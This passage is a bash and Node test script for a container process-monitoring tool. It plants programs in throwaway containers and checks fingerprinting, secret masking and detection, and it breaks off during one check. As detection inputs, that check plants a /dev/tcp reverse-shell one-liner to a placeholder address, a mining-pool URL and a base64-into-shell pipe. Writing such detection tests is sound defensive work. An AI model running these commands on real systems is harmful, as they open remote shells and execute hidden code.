#!/usr/bin/env bash
# Box check of the whole process inventory: the real sampler, the real reader (podman unshare,
# readerHelper.py) and the Router's real inputs (container list, registry stamp, location rules),
# built the way the Router builds them, against throwaway containers. No Router is started and the
# `ploinky` command is never run: the inventory runs inside this script's own Node process.
#
# Run it INSIDE the Ploinky Box, fed over standard input:
#   bash -s < inventory-box-check.sh            scoped pass: every real agent is switched off, so
#                                               only the throwaway containers are ever read
#   bash -s -- fleet < inventory-box-check.sh   fleet pass: every agent monitored, read-only, for
#                                               attribution and cost; run it only after a clean
#                                               scoped pass
# The worktree and the live workspace must be visible inside the Box at the same absolute paths.
#
# Safety: it refuses to start if one of its container names already exists, creates only the three
# containers named below (names outside the "ploinky_" prefix, own IPC namespace, no network),
# binds only folders of its own scratch directory under /tmp, changes no agent container and no
# workspace file, removes only what it created, by exact name, and sends no signal to any process.
# The root-run container has SYS_ADMIN inside its own user namespace only, to mount a tmpfs.
#
# Output: one PASS, FAIL or SKIP line per case, INFO lines with measurements; the exit status is
# non-zero on any FAIL.
set -euo pipefail

MODE="${1:-scoped}"
WORKTREE="/Users/danielsava/work/file-parser/.worktrees/ploinky-security-monitor"
LIVE_WORKSPACE="/Users/danielsava/work/file-parser"
NODE=/usr/local/bin/node
IMAGE="07fd7e99fa11ca9bab2f06792e94fff2952bb30fcc8f6703227e96cde64fa7f1"
IMAGE2_SHORT="9be410e06dad"
NAME_A="secmon-phase1-inv-a"
NAME_B="secmon-phase1-inv-b"
NAME_R="secmon-phase1-inv-r"
ATTEMPTED=0
SCRATCH=""
FAILURES=0

cleanup() {
    # The names were absent before this script ran, so a container of that name is this script's.
    if [ "$ATTEMPTED" = 1 ]; then
        for name in "$NAME_A" "$NAME_B" "$NAME_R"; do
            podman rm -f -t 2 "$name" >/dev/null 2>&1 </dev/null || true
        done
    fi
    case "$SCRATCH" in
        /tmp/secmon-phase1-inv.*) rm -rf -- "$SCRATCH" ;;
    esac
}
trap cleanup EXIT

result() { [ "$1" != FAIL ] || FAILURES=$((FAILURES + 1)); printf '%s %s%s\n' "$1" "$2" "${3:+: $3}"; }
setup_fail() { result FAIL setup "$1"; exit 1; }
helpers_running() {
    local p n=0 exe cmd
    for p in /proc/[0-9]*; do
        exe="$(readlink "$p/exe" 2>/dev/null || true)"
        case "$exe" in *python*) ;; *) continue ;; esac
        cmd="$(tr '\0' ' ' < "$p/cmdline" 2>/dev/null || true)"
        case "$cmd" in *readerHelper.py*) n=$((n + 1)) ;; esac
    done
    echo "$n"
}

case "$MODE" in scoped|fleet) ;; *) setup_fail "unknown mode $MODE" ;; esac
for file in "$WORKTREE/cli/server/workspaceProcesses/routerInputs.mjs" "$LIVE_WORKSPACE/.ploinky/agents.json" "$NODE" /usr/bin/podman /usr/bin/python3; do
    [ -e "$file" ] || setup_fail "missing $file"
done
podman image exists "$IMAGE" </dev/null || setup_fail "image $IMAGE is not present (it is never pulled)"
podman image exists "$IMAGE2_SHORT" </dev/null || setup_fail "image $IMAGE2_SHORT is not present (it is never pulled)"
IMAGE2="$(podman image inspect -f '{{.Id}}' "$IMAGE2_SHORT" </dev/null)"
for name in "$NAME_A" "$NAME_B" "$NAME_R"; do
    if podman container exists "$name" </dev/null; then setup_fail "container $name already exists; not touching it"; fi
done
[ "$(helpers_running)" = 0 ] || setup_fail "a reader helper is already running in this Box"
SCRATCH="$(mktemp -d /tmp/secmon-phase1-inv.XXXXXX)"
podman ps -a --format '{{.Names}}' </dev/null | sort > "$SCRATCH/before.txt"
ls -A /dev/shm | sort > "$SCRATCH/shm-before.txt"

mkdir -p "$SCRATCH/code" "$SCRATCH/home-a" "$SCRATCH/home-b"
printf 'setInterval(() => {}, 1e6); // phase1 tool\n' > "$SCRATCH/code/tool.js"
printf 'setInterval(() => {}, 1e6); // phase1 private\n' > "$SCRATCH/home-a/private.js"
chmod 755 "$SCRATCH" "$SCRATCH/code" "$SCRATCH/home-a" "$SCRATCH/home-b"
chmod 644 "$SCRATCH/code/tool.js" "$SCRATCH/home-a/private.js"

cat > "$SCRATCH/driver.mjs" <<'JS'
import { execFile } from 'node:child_process';
import crypto from 'node:crypto';
import fs from 'node:fs';
import { promisify } from 'node:util';

const plan = JSON.parse(process.argv[2]);
const run = promisify(execFile);
const { a: A, b: B, r: R } = plan.names;
const OWN = [A, B, R];
const AGENT = { [A]: 'secmonTest/agentA', [B]: 'secmonTest/agentB', [R]: 'secmonTest/agentR' };
const MIB = 1024 * 1024;
const CANARIES = ['argcanary7731x', 'argcanary7733z', 'argcanary7734u', 'argcanary7735bearerxx', 'envcanary9912x', 'offcanaryid8841x', 'offcanaryname8842x'];
const results = [];
const everything = [];
const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
const first = (...problems) => problems.find(Boolean) || null;
const info = (text) => console.log(`INFO ${text}`);

function report(kind, name, detail) {
    results.push(kind);
    console.log(`${kind} ${name}${detail ? `: ${String(detail).slice(0, 900)}` : ''}`);
}
async function check(name, body) {
    try {
        const out = await body();
        if (out && out.skip) report('SKIP', name, out.skip);
        else if (out) report('FAIL', name, out);
        else report('PASS', name);
    } catch (error) {
        report('FAIL', name, `threw ${error?.code || ''} ${error?.message || error}`);
    }
}

// ----- the container engine: only this script's own containers are ever created, entered or removed -----
const mine = (name) => { if (!OWN.includes(name)) throw new Error(`not a test container: ${name}`); return name; };
async function podman(args, options = {}) {
    const { stdout } = await run('/usr/bin/podman', args, { maxBuffer: 32 * MIB, timeout: 90_000, ...options });
    return stdout;
}
const BASE = ['--pull=never', '--network', 'none', '--cgroups=disabled', '--init', '--ipc', 'private'];
const AS_USER = ['--userns=keep-id:uid=1000,gid=1000', '--user', '1000:1000'];
const attestations = new Map();
async function startContainer(name, extra, image, command) {
    mine(name);
    const binds = [];
    for (let i = 0; i < extra.length; i += 1) {
        if (extra[i] !== '-v') continue;
        const [source, destination, mode] = String(extra[++i]).split(':');
        if (!source.startsWith(`${plan.scratch}/`) || !destination || !['ro', 'rw'].includes(mode)) throw new Error('unexpected fixture bind');
        binds.push({ source, destination, rw: mode === 'rw' });
    }
    const origins = captureWorkspaceProcessOrigins(plan.liveWorkspace, binds);
    attestations.delete(name);
    const containerId = String(await podman(['run', '-d', '--name', name, ...BASE, ...extra, image, ...command])).trim();
    if (!/^[0-9a-f]{64}$/.test(containerId)) throw new Error('missing created fixture container identity');
    if (origins) origins.rootIdentity = captureWorkspaceProcessRoot('/usr/bin/podman', containerId);
    const [repoName, agentName] = AGENT[name].split('/');
    attestations.set(name, { type: 'agent', containerId, repoName, agentName, instanceId: containerId.slice(0, 12),
        enableGeneration: 'g1', config: { workspaceProcessOrigins: origins, workspaceProcessCredentialMount: null,
            binds: binds.map((bind) => ({ source: bind.source, target: bind.destination, ro: !bind.rw })) } });
}
const removeContainer = (name) => podman(['rm', '-f', '-t', '2', mine(name)]);
const inside = (name, argv) => podman(['exec', mine(name), ...argv]);
const plant = (name, argv, env = []) => podman(['exec', '-d', ...env.flatMap((pair) => ['-e', pair]), mine(name), ...argv]);
const digestIn = async (name, file) => (await inside(name, ['sha256sum', file])).split(' ')[0];

async function testEntries() {
    const list = [];
    for (const name of OWN) {
        let facts;
        try { facts = JSON.parse(await podman(['container', 'inspect', name]))[0]; } catch { continue; }
        if (!facts?.State?.Running) continue;
        const [repoName, agentName] = AGENT[name].split('/');
        list.push({
            containerName: name, containerId: String(facts.Id || ''), repoName, agentName,
            containerImage: String(facts.ImageName || ''), imageId: String(facts.Image || ''),
            state: { running: true, pid: Number(facts.State.Pid) }, mergedDir: String(facts.GraphDriver?.Data?.MergedDir || ''),
            mounts: (facts.Mounts || []).map((mount) => ({ source: String(mount.Source || ''),
                target: String(mount.Destination || ''), readOnly: mount.RW === false })),
        });
    }
    return list;
}

// Exercise the same producer, reader and catalog join as the Router. Only test-owned
// throwaway containers have launch records supplied by this fixture.
const base = `${plan.worktree}/cli/server/workspaceProcesses`;
const inputs = await import(`${base}/routerInputs.mjs`);
const { createProcessInventory } = await import(`${base}/inventory.mjs`);
const { createReader } = await import(`${base}/readerClient.mjs`);
const docker = `${plan.worktree}/cli/sandbox/docker`;
const { captureWorkspaceProcessOrigins, captureWorkspaceProcessRoot } = await import(`${docker}/workspaceProcessOrigins.mjs`);
const { collectLiveAgentContainersStrictAsync, getAgentsRegistry } = await import(`${docker}/containerRegistry.js`);
const reader = createReader();
const realLister = inputs.createContainerLister({ reader });
let listCalls = 0;
const makeListContainers = (activeReader) => inputs.createContainerLister({
    reader: activeReader,
    async collect() {
        listCalls += 1;
        const [real, own] = await Promise.all([collectLiveAgentContainersStrictAsync(), testEntries()]);
        return [...real, ...own];
    },
    readRegistry: () => ({ ...getAgentsRegistry(), ...Object.fromEntries(attestations) }),
});
const listContainers = makeListContainers(reader);

function follow(inventory, cursor = null) {
    const records = [];
    const subscription = inventory.subscribe({ cursor, onRecord: (record) => { records.push(record); everything.push(record); } });
    return { records, close: () => subscription.close() };
}
async function until(label, probe, timeoutMs = 15_000) {
    const end = Date.now() + timeoutMs;
    for (;;) {
        const value = probe();
        if (value) return value;
        if (Date.now() > end) throw new Error(`timed out after ${timeoutMs} ms waiting for ${label}`);
        await sleep(100);
    }
}
function programsIn(records, from = 0) {
    const out = [];
    for (let at = from; at < records.length; at += 1) {
        const record = records[at];
        if (record.t === 'snapshot') for (const program of record.programs) out.push(program);
        else if ((record.t === 'started' || record.t === 'changed') && record.program) out.push(record.program);
    }
    return out;
}
const sameId = (x, y) => x.pid === y.pid && x.start === y.start && x.gen === y.gen;
const idOf = (program) => ({ pid: program.pid, start: program.start, gen: program.gen });
const lastProgram = (records, agent, test, from = 0) => programsIn(records, from).filter((program) => program.owner?.agent === agent && test(program)).at(-1) || null;
const says = (token) => (program) => String(program.cmd?.text || '').includes(token);
function fingerprintOf(records, id, which) {
    for (let at = records.length - 1; at >= 0; at -= 1) {
        const record = records[at];
        if (record.t === 'fingerprint' && record.which === which && sameId(record.id, id)) return record;
        if (record.t !== 'snapshot') continue;
        for (const program of record.programs) {
            if (!sameId(program, id)) continue;
            const print = which === 'exe' ? program.exe?.fingerprint : program.script?.fingerprint;
            if (print) return print;
        }
    }
    return null;
}
async function bodyOf(stream) {
    const hash = crypto.createHash('sha256');
    let bytes = 0;
    let peak = process.memoryUsage().rss;
    for await (const chunk of stream) {
        hash.update(chunk);
        bytes += chunk.length;
        peak = Math.max(peak, process.memoryUsage().rss);
    }
    return { sha256: hash.digest('hex'), bytes, peak };
}
const cursorOf = (records) => { const last = records.filter((record) => record.e && record.s > 0).at(-1); return last ? `${last.e}.${last.s}` : null; };
const gaps = (records, reason, scope) => records.filter((record) => record.t === 'gap' && record.reason === reason && (scope === undefined || record.scope === scope));

function helperProcesses() {
    const found = [];
    for (const name of fs.readdirSync('/proc')) {
        if (!/^\d+$/.test(name)) continue;
        try {
            if (!fs.readFileSync(`/proc/${name}/cmdline`, 'utf8').includes('readerHelper.py')) continue;
            if (!fs.readlinkSync(`/proc/${name}/exe`).includes('python')) continue;
            found.push(Number(name));
        } catch { /* gone */ }
    }
    return found;
}
function commandLineChildren() {
    const found = [];
    for (const name of fs.readdirSync('/proc')) {
        if (!/^\d+$/.test(name)) continue;
        try {
            if (!fs.readFileSync(`/proc/${name}/cmdline`, 'utf8').includes('commandLineChild.mjs')) continue;
            const fields = fs.readFileSync(`/proc/${name}/stat`, 'utf8').replace(/^.*\) /, '').split(' ');
            if (Number(fields[1]) === process.pid) found.push(Number(name));
        } catch { /* gone */ }
    }
    return found;
}
function cpuSecondsOf(pids) {
    let ticks = 0;
    for (const pid of pids) {
        try {
            const fields = fs.readFileSync(`/proc/${pid}/stat`, 'utf8').replace(/^.*\) /, '').split(' ');
            ticks += Number(fields[11]) + Number(fields[12]) + Number(fields[13]) + Number(fields[14]);
        } catch { /* gone */ }
    }
    return ticks / 100;
}
async function measureCpu(label, seconds) {
    const calls = listCalls;
    const own = process.cpuUsage();
    const helpers = helperProcesses();
    const children = commandLineChildren();
    const before = cpuSecondsOf(helpers);
    const childBefore = cpuSecondsOf(children);
    await sleep(seconds * 1000);
    const used = process.cpuUsage(own);
    const helperUsed = cpuSecondsOf(helpers) - before;
    const childUsed = cpuSecondsOf(children) - childBefore;
    const total = (used.user + used.system) / 1e6 + helperUsed + childUsed;
    const percent = (total / seconds) * 100;
    info(`${label}: ${percent.toFixed(2)}% of one core over ${seconds} s (this process ${((used.user + used.system) / 1e6).toFixed(2)} s, reader helper ${helperUsed.toFixed(2)} s, command-line child ${childUsed.toFixed(2)} s in ${children.length} process); container list asked ${listCalls - calls} times; resident ${Math.round(process.memoryUsage().rss / MIB)} MiB`);
    return { percent, listCalls: listCalls - calls };
}

let realAgents = [];
async function readFleet() {
    const list = await realLister();
    const engine = (await podman(['ps', '--format', '{{.Names}}'])).split('\n').filter((name) => name.startsWith('ploinky_')).sort();
    const listed = list.map((container) => container.name).sort();
    realAgents = [...new Set(list.map((container) => container.agent))].sort();
    const incomplete = list.filter((container) => !(container.firstPid > 0) || !container.imageId || !container.instance || !container.mounts.length);
    info(`live fleet: ${list.length} containers of ${realAgents.length} agents`);
    return first(
        JSON.stringify(engine) !== JSON.stringify(listed) && `the engine runs ${engine.length} agent containers, the list has ${listed.length}; not listed: ${engine.filter((name) => !listed.includes(name)).join(', ')}`,
        incomplete.length && `incomplete entries: ${incomplete.map((container) => container.name).join(', ')}`,
    );
}

async function scopedPass() {
    await check('the real container list names every running agent container, with first process, image and mounts', readFleet);
    if (!realAgents.length) { report('FAIL', 'scoped pass', 'the real agents are not known, so they cannot be switched off; nothing else was run'); return; }

    await startContainer(A, [...AS_USER, '-v', `${plan.scratch}/code:/code:ro`, '-v', `${plan.scratch}/home-a:/root:rw`], plan.image, ['sleep', '600']);
    await startContainer(B, [...AS_USER, '-v', `${plan.scratch}/code:/code:ro`, '-v', `${plan.scratch}/home-b:/root:rw`], plan.image, ['sleep', '601']);
    await inside(A, ['sh', '-c', [
        'for n in prog-a1 prog-a8 prog-a27 prog-big "x (deleted)"; do cp /bin/sleep "/tmp/$n" || exit 1; done',
        'truncate -s 200M /tmp/prog-big',
        'printf "// SECMON-PHASE1-TEST-MARKER\\nsetInterval(() => {}, 1e6);\\n" > /tmp/marker.js',
        'ln -s /tmp/marker.js /tmp/link.js',
        'printf "setInterval(() => {}, 1e6); // AAAA\\n" > /tmp/rw.js',
        'printf "setInterval(() => {}, 1e6); // v1\\n" > /tmp/rep.js',
        'printf "setInterval(() => { process.title = \\"retitled-\\" + Date.now(); }, 1000);\\n" > /tmp/retitle.js',
        'mkfifo /tmp/fifo.js',
        'for i in 1 2 3 4 5 6 7 8 9; do mkfifo /tmp/burst$i.js || exit 1; done',
        'printf "process.on(\\"uncaughtException\\", () => {}); setInterval(() => {}, 1e6);\\n" > /tmp/keep.js',
    ].join(' && ')]);
    await inside(B, ['cp', '/bin/sleep', '/tmp/prog-b4']);
    const sleepDigest = await digestIn(A, '/bin/sleep');

    const { inventory } = inputs.createRouterInventory({ reader, listContainers });
    let revision = 1;
    const setPolicy = (off, scanPrivateHome = []) => inventory.setPolicy({ revision: revision++, off, scanPrivateHome }, { setBy: 'agent:secmonTest/driver' });
    // A program first seen on a poll that sends a snapshot is in that snapshot and has no `started` record of its own.
    const started = (records, agent, test, timeoutMs = 12_000, from = 0) => until('the program in the stream', () => {
        for (let at = from; at < records.length; at += 1) {
            const record = records[at];
            if (record.t === 'started' && record.program.owner?.agent === agent && test(record.program)) return record.program;
            if (record.t === 'snapshot') {
                const found = record.programs.find((program) => program.owner?.agent === agent && test(program));
                if (found) return found;
            }
        }
        return null;
    }, timeoutMs);
    let s1 = follow(inventory);
    let supported = false;

    await check('supported deployment; before a switch list the stream carries only the gap', async () => {
        const hello = s1.records[0];
        supported = hello?.supported === true;
        if (!supported) return `not supported: ${hello?.reason}`;
        await until('three polls', () => inventory.status().completedPolls >= 3, 20_000);
        const kinds = [...new Set(s1.records.map((record) => record.t))];
        return first(
            hello.t !== 'hello' && 'the first record is not a hello',
            hello.policy !== null && 'a policy before any was sent',
            hello.intervalMs !== 1000 && `interval ${hello.intervalMs}`,
            !gaps(s1.records, 'monitoring-off', 'all').length && 'no monitoring-off gap for all',
            kinds.some((kind) => kind !== 'hello' && kind !== 'gap') && `records before a switch list: ${kinds}`,
        );
    });
    if (!supported) { inventory.close(); return; }

    await check('a switch list starts the details: echo, closed gap, one gap per switched-off agent, snapshot', async () => {
        const answer = setPolicy(realAgents);
        if (!answer.ok) return `the policy was refused: ${answer.code}`;
        await until('a snapshot', () => s1.records.find((record) => record.t === 'snapshot'), 25_000);
        await sleep(2500);
        const programs = programsIn(s1.records);
        const byOwner = {};
        for (const program of programs) { const key = program.owner?.agent || program.owner?.kind; byOwner[key] = (byOwner[key] || 0) + 1; }
        info(`programs in the first snapshot and after, by owner: ${JSON.stringify(byOwner)}`);
        const mainA = lastProgram(s1.records, AGENT[A], says('sleep 600'));
        const closed = gaps(s1.records, 'monitoring-off', 'all').find((gap) => gap.to > gap.from);
        const notAnnounced = realAgents.filter((agent) => !gaps(s1.records, 'monitoring-off', agent).length);
        const ploinky = programs.filter((program) => program.owner?.kind === 'ploinky').map((program) => program.name);
        if (mainA) info(`owner of the test agent: ${JSON.stringify(mainA.owner)}`);
        return first(
            !s1.records.some((record, at) => at > 0 && record.t === 'hello' && record.policy?.revision === 1) && 'no numbered hello echoing the switch list',
            !closed && 'the gap for all was not closed',
            notAnnounced.length && `no monitoring-off gap for ${notAnnounced.join(', ')}`,
            !mainA && 'the test agent\'s own program is not in the stream',
            mainA && (mainA.owner.kind !== 'agent' || mainA.owner.container !== A || mainA.owner.imageId !== plan.image || !mainA.owner.instance) && `owner ${JSON.stringify(mainA.owner)}`,
            mainA && mainA.origin !== 'tree' && `origin ${mainA.origin} for the container's own program`,
            !ploinky.includes('pasta') && `no pasta among Ploinky's own programs: ${[...new Set(ploinky)].join(', ')}`,
            !ploinky.includes('conmon') && 'no conmon among Ploinky\'s own programs',
        );
    });

    await check('A1 a program planted under /tmp: path, world-writable directory, exec origin and fingerprint', async () => {
        const began = Date.now();
        await plant(A, ['/tmp/prog-a1', '31001']);
        const program = await started(s1.records, AGENT[A], says('31001'));
        const seen = Date.now() - began;
        const print = await until('its fingerprint', () => fingerprintOf(s1.records, idOf(program), 'exe'), 20_000);
        info(`A1 reported ${seen} ms after the exec call; exe ${JSON.stringify(program.exe)}; fingerprint after ${Date.now() - began} ms`);
        return first(
            program.exe.path !== '/tmp/prog-a1' && `path ${program.exe.path}`,
            program.exe.dirWorldWritable !== true && `dirWorldWritable ${program.exe.dirWorldWritable}`,
            program.exe.location !== 'agent-root' && `location ${program.exe.location}`,
            program.exe.deleted !== false && 'reported as deleted',
            program.origin !== 'exec' && `origin ${program.origin}`,
            program.script.status !== 'none' && `script status ${program.script.status}`,
            print.sha256 !== sleepDigest && `fingerprint ${JSON.stringify(print)}, expected ${sleepDigest}`,
        );
    });

    await check('A2 a script: found, fingerprinted, and its bytes and the program\'s are handed over with the reported fingerprints', async () => {
        const want = await digestIn(A, '/tmp/marker.js');
        await plant(A, ['node', '/tmp/marker.js', '32001']);
        const program = await started(s1.records, AGENT[A], says('32001'));
        const print = await until('the script fingerprint', () => fingerprintOf(s1.records, idOf(program), 'script'), 20_000);
        const exePrint = await until('the executable fingerprint', () => fingerprintOf(s1.records, idOf(program), 'exe'), 60_000);
        const got = await inventory.resolveFile({ id: idOf(program), which: 'script', sha256: print.sha256 });
        if (!got.ok) return `the script was refused: ${got.code}`;
        const body = await bodyOf(got.stream);
        const wrong = await inventory.resolveFile({ id: idOf(program), which: 'script', sha256: '0'.repeat(64) });
        wrong.stream?.destroy?.();
        const exe = await inventory.resolveFile({ id: idOf(program), which: 'exe', sha256: exePrint.sha256 });
        if (!exe.ok) return `the executable was refused: ${exe.code}`;
        const exeBody = await bodyOf(exe.stream);
        return first(
            program.script.status !== 'found' && `script status ${program.script.status}`,
            program.script.path !== '/tmp/marker.js' && `script path ${program.script.path}`,
            program.script.location !== 'agent-root' && `script location ${program.script.location}`,
            print.sha256 !== want && `script fingerprint ${JSON.stringify(print)}, expected ${want}`,
            body.sha256 !== want && 'the bytes handed over do not have the reported fingerprint',
            got.size !== body.bytes && `size ${got.size} announced, ${body.bytes} sent`,
            (wrong.ok !== false || wrong.code !== 'version_changed') && `a request with another fingerprint answered ${JSON.stringify({ ok: wrong.ok, code: wrong.code })}`,
            exeBody.sha256 !== exePrint.sha256 && 'the executable bytes do not have the reported fingerprint',
            exe.size !== exeBody.bytes && `executable size ${exe.size} announced, ${exeBody.bytes} sent`,
        );
    });

    await check('A8 a program that runs 2.5 seconds: start, exit and its fingerprint', async () => {
        await plant(A, ['/tmp/prog-a8', '2.5']);
        const program = await started(s1.records, AGENT[A], (p) => p.exe.path === '/tmp/prog-a8');
        const gone = await until('the exit record', () => s1.records.find((record) => record.t === 'exited' && sameId(record.id, idOf(program))), 10_000);
        const print = await until('its fingerprint', () => fingerprintOf(s1.records, idOf(program), 'exe'), 15_000);
        return first(gone.partial && 'the exit is marked partial', print.sha256 !== sleepDigest && `fingerprint ${JSON.stringify(print)}`);
    });

    await check('A6 secrets in arguments are masked and the environment is never reported', async () => {
        await plant(A, ['sh', '-c', 'sleep 33001; true', 'sh', '--password=argcanary7731x', 'SECRET_TOKEN=argcanary7733z',
            'https://user:argcanary7734u@example.invalid/x', 'Authorization: Bearer argcanary7735bearerxx', '--db-token', 'argcanary7732y'],
        ['SECMON_ENV_CANARY=envcanary9912x']);
        const child = await started(s1.records, AGENT[A], says('sleep 33001'));
        const shell = await until('the shell that carries the arguments', () => lastProgram(s1.records, AGENT[A], (p) => p.pid === child.ppid), 10_000);
        await sleep(1500);
        const text = JSON.stringify(s1.records);
        const leaked = CANARIES.filter((canary) => text.includes(canary));
        info(`A6 shell command as reported: ${JSON.stringify(shell.cmd)} masked=${shell.signals.masked}`);
        info(`A6 a secret given as a separate word after --db-token ${text.includes('argcanary7732y') ? 'IS VISIBLE in the stream' : 'is masked'}`);
        return first(leaked.length && `visible in the stream: ${leaked.join(', ')}`, !(shell.signals.masked >= 1) && `masked count ${shell.signals.masked}`);
    });

    await check('A21 a script reached through a link inside the agent has the fingerprint of the linked file', async () => {
        const want = await digestIn(A, '/tmp/marker.js');
        await plant(A, ['node', '/tmp/link.js', '39101']);
        const program = await started(s1.records, AGENT[A], says('39101'));
        const print = await until('the script fingerprint', () => fingerprintOf(s1.records, idOf(program), 'script'), 20_000);
        return first(program.script.status !== 'found' && `script status ${program.script.status}`, print.sha256 !== want && `fingerprint ${JSON.stringify(print)}`);
    });

    await check('A22 a script rewritten in place, same size and restored time, gets a new fingerprint', async () => {
        await plant(A, ['node', '/tmp/rw.js', '39001']);
        const one = await started(s1.records, AGENT[A], says('39001'));
        const before = await until('the first fingerprint', () => fingerprintOf(s1.records, idOf(one), 'script'), 20_000);
        await inside(A, ['sh', '-c', 'm=$(stat -c %y /tmp/rw.js) && printf "setInterval(() => {}, 1e6); // BBBB\\n" > /tmp/rw.js && touch -d "$m" /tmp/rw.js']);
        const want = await digestIn(A, '/tmp/rw.js');
        await plant(A, ['node', '/tmp/rw.js', '39002']);
        const two = await started(s1.records, AGENT[A], says('39002'));
        const after = await until('the second fingerprint', () => fingerprintOf(s1.records, idOf(two), 'script'), 20_000);
        return first(!before.sha256 && `first ${JSON.stringify(before)}`, after.sha256 === before.sha256 && 'the fingerprint did not change', after.sha256 !== want && `second ${JSON.stringify(after)}, expected ${want}`);
    });

    await check('A23 a script that is a named pipe is refused, and the one-second rhythm holds', async () => {
        const polls = inventory.status().completedPolls;
        const began = Date.now();
        await plant(A, ['node', '/tmp/fifo.js', '39201']);
        const program = await started(s1.records, AGENT[A], says('39201'));
        const print = await until('an answer for the script', () => fingerprintOf(s1.records, idOf(program), 'script') || (program.script.status !== 'found' ? { status: program.script.status } : null), 12_000);
        await sleep(Math.max(0, 8000 - (Date.now() - began)));
        const rate = (inventory.status().completedPolls - polls) / ((Date.now() - began) / 1000);
        info(`A23 answer ${JSON.stringify(print)}; ${rate.toFixed(2)} polls per second meanwhile`);
        return first(print.sha256 && 'a named pipe was fingerprinted', rate < 0.8 && `only ${rate.toFixed(2)} polls per second`);
    });

    await check('A27 a shell that replaces itself: next generation, two fingerprints; deleting the file sets the flag', async () => {
        await plant(A, ['sh', '-c', 'sleep 4.027; exec /tmp/prog-a27 300']);
        const child = await started(s1.records, AGENT[A], says('sleep 4.027'));
        const shell = await until('the shell', () => lastProgram(s1.records, AGENT[A], (p) => p.pid === child.ppid && p.exe.path !== '/tmp/prog-a27'), 8000);
        const replaced = await until('the changed record', () => s1.records.find((record) => record.t === 'changed' && record.what === 'executable' && record.id.pid === shell.pid && record.program.exe.path === '/tmp/prog-a27'), 15_000);
        const shellPrint = await until('the shell fingerprint', () => fingerprintOf(s1.records, idOf(shell), 'exe'), 15_000);
        const newPrint = await until('the new fingerprint', () => fingerprintOf(s1.records, replaced.id, 'exe'), 15_000);
        const deletedAt = Date.now();
        await inside(A, ['rm', '/tmp/prog-a27']);
        const flagged = await until('the deleted flag', () => s1.records.find((record) => record.t === 'changed' && record.id.pid === shell.pid && record.program.exe.deleted === true), 12_000);
        info(`A27 deleted flag after ${Date.now() - deletedAt} ms; path now ${flagged.program.exe.path}`);
        return first(
            replaced.id.gen !== shell.gen + 1 && `generation ${replaced.id.gen} after ${shell.gen}`,
            replaced.id.start !== shell.start && 'the start time changed',
            newPrint.sha256 !== sleepDigest && `new fingerprint ${JSON.stringify(newPrint)}`,
            (!shellPrint.sha256 || shellPrint.sha256 === sleepDigest) && `shell fingerprint ${JSON.stringify(shellPrint)}`,
        );
    });

    await check('A27 a program merely named "x (deleted)" is not reported as deleted', async () => {
        await plant(A, ['/tmp/x (deleted)', '36001']);
        const program = await started(s1.records, AGENT[A], says('36001'));
        await sleep(7000);
        const flagged = s1.records.find((record) => record.t === 'changed' && record.id.pid === program.pid && record.program.exe.deleted === true);
        const print = await until('its fingerprint', () => fingerprintOf(s1.records, idOf(program), 'exe'), 15_000);
        return first(program.exe.deleted !== false && 'reported deleted at once', flagged && 'reported deleted later',
            !(program.exe.path === null && program.exe.pathWithheld === true) && `a path with a space in it is published: ${JSON.stringify(program.exe)}`,
            program.exe.path === '/tmp/x' && 'the path of another file',
            print.sha256 !== sleepDigest && `fingerprint ${JSON.stringify(print)}`);
    });

    await check('A27 a program that rewrites its own arguments keeps its generation and is reported at most once a minute', async () => {
        await plant(A, ['node', '/tmp/retitle.js', '35001']);
        const program = await started(s1.records, AGENT[A], says('35001'));
        await sleep(13_000);
        const changes = s1.records.filter((record) => record.t === 'changed' && record.id.pid === program.pid);
        const print = await until('the executable fingerprint', () => fingerprintOf(s1.records, idOf(program), 'exe'), 30_000);
        const got = await inventory.resolveFile({ id: idOf(program), which: 'exe', sha256: print.sha256 });
        got.stream?.destroy?.();
        info(`A27 argument changes reported in 13 s: ${JSON.stringify(changes.map((record) => ({ what: record.what, count: record.count, gen: record.id.gen })))}`);
        return first(
            changes.some((record) => record.what === 'executable' || record.id.gen !== program.gen) && 'the generation changed',
            changes.filter((record) => record.what === 'arguments').length > 1 && 'more than one arguments record',
            !got.ok && `the executable was refused: ${got.code}`,
        );
    });

    await check('A28 a script in the private home is fingerprinted but not handed over, until the switch list allows it', async () => {
        const want = await digestIn(A, '/root/private.js');
        await plant(A, ['node', '/root/private.js', '37001']);
        const program = await started(s1.records, AGENT[A], says('37001'));
        const print = await until('the script fingerprint', () => fingerprintOf(s1.records, idOf(program), 'script'), 20_000);
        const refused = await inventory.resolveFile({ id: idOf(program), which: 'script', sha256: print.sha256 });
        refused.stream?.destroy?.();
        const answer = setPolicy(realAgents, [AGENT[A]]);
        await sleep(1500);
        const allowed = await inventory.resolveFile({ id: idOf(program), which: 'script', sha256: print.sha256 });
        const body = allowed.ok ? await bodyOf(allowed.stream) : null;
        return first(
            program.script.location !== 'private-home' && `location ${program.script.location}`,
            print.sha256 !== want && `fingerprint ${JSON.stringify(print)}`,
            (refused.ok !== false || refused.code !== 'restricted_location') && `first request answered ${JSON.stringify({ ok: refused.ok, code: refused.code })}`,
            !answer.ok && `the second policy was refused: ${answer.code}`,
            !allowed.ok && `still refused after it was allowed: ${allowed.code}`,
            body && body.sha256 !== want && 'the bytes handed over do not have the reported fingerprint',
        );
    });

    await check('A28 a script replaced after it was seen is never handed over as the old one', async () => {
        await plant(A, ['node', '/tmp/rep.js', '38001']);
        const program = await started(s1.records, AGENT[A], says('38001'));
        const print = await until('the script fingerprint', () => fingerprintOf(s1.records, idOf(program), 'script'), 20_000);
        await inside(A, ['sh', '-c', 'printf "setInterval(() => {}, 1e6); // v2\\n" > /tmp/rep.new && mv /tmp/rep.new /tmp/rep.js']);
        const got = await inventory.resolveFile({ id: idOf(program), which: 'script', sha256: print.sha256 });
        if (!got.ok) { info(`A28 replaced script: refused with ${got.code}`); return got.code !== 'version_changed' && `refused with ${got.code}`; }
        const body = await bodyOf(got.stream);
        info('A28 replaced script: the version that was seen is still held and was handed over');
        return body.sha256 !== print.sha256 && 'bytes with another fingerprint than the reported one were handed over';
    });

    await check('A33 signals from the full command line: mining scheme, /dev/tcp, base64 into a shell, truncation', async () => {
        const many = Array.from({ length: 70 }, (_, at) => `harmless${at}`);
        await plant(A, ['sh', '-c', 'sleep 40001; true', 'sh', 'stratum+tcp://pool.invalid:3333']);
        await plant(A, ['sh', '-c', 'sleep 40002; true', 'sh', 'bash -i >& /dev/tcp/192.0.2.1/4444 0>&1']);
        await plant(A, ['sh', '-c', 'sleep 40003; true', 'sh', ...many, `${'x'.repeat(5000)} ; echo aGk= | base64 -d | sh`]);
        const found = [];
